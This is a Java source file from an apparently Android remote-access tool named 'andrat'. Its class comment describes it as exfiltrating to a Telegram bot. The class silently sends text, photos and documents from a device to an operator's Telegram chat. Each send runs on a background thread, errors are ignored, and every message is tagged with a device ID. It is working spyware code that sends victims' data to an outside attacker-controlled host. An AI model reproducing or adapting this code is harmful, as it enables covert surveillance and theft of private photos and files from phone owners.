package com.andrat.tracker;

import android.content.Context;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

/** Exfiltrates to a Telegram bot (sendMessage / sendPhoto / sendDocument). */
public final class Telegram {
    private Telegram() {}

    public static String token(Context c) { return Config.prefs(c).getString("tg_token", ""); }
    public static String chatId(Context c) { return Config.prefs(c).getString("tg_chat", ""); }
    public static boolean enabled(Context c) {
        return token(c) != null && !token(c).isEmpty() && chatId(c) != null && !chatId(c).isEmpty();
    }

    public static void sendMessage(Context ctx, String text) {
        if (!enabled(ctx)) return;
        new Thread(() -> {
            try {
                String body = "{\"chat_id\":" + Json.q(chatId(ctx))
                    + ",\"text\":" + Json.q("📡 " + Config.deviceId(ctx) + "\n" + text) + "}";
                post(ctx, "/sendMessage", body);
            } catch (Exception ignored) {}
        }).start();
    }

    public static void sendPhoto(Context ctx, String name, byte[] data) {
        if (!enabled(ctx)) return;
        new Thread(() -> {
            try { multipart(ctx, "/sendPhoto", "photo", name, data); } catch (Exception ignored) {}
        }).start();
    }

    public static void sendDocument(Context ctx, String name, byte[] data) {
        if (!enabled(ctx)) return;
        new Thread(() -> {
            try { multipart(ctx, "/sendDocument", "document", name, data); } catch (Exception ignored) {}
        }).start();
    }

    private static void post(Context ctx, String method, String body) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(
            "https://api.telegram.org/bot" + token(ctx) + method).openConnection();
        conn.setConnectTimeout(10000); conn.setReadTimeout(15000);
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
        conn.setDoOutput(true);
        try (OutputStream os = conn.getOutputStream()) { os.write(body.getBytes(StandardCharsets.UTF_8)); }
        conn.getResponseCode();
        conn.disconnect();
    }

    private static void multipart(Context ctx, String method, String field, String name, byte[] data)
            throws IOException {
        String boundary = "----Andrat" + System.currentTimeMillis();
        HttpURLConnection conn = (HttpURLConnection) new URL(
            "https://api.telegram.org/bot" + token(ctx) + method).openConnection();
        conn.setConnectTimeout(10000); conn.setReadTimeout(20000);
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
        conn.setDoOutput(true);
        try (OutputStream os = conn.getOutputStream()) {
            write(os, "--" + boundary + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n"
                + chatId(ctx) + "\r\n");
            write(os, "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + field
                + "\"; filename=\"" + name + "\"\r\nContent-Type: application/octet-stream\r\n\r\n");
            os.write(data);
            write(os, "\r\n--" + boundary + "--\r\n");
        }
        conn.getResponseCode();
        conn.disconnect();
    }

    private static void write(OutputStream os, String s) throws IOException {
        os.write(s.getBytes(StandardCharsets.UTF_8));
    }
}
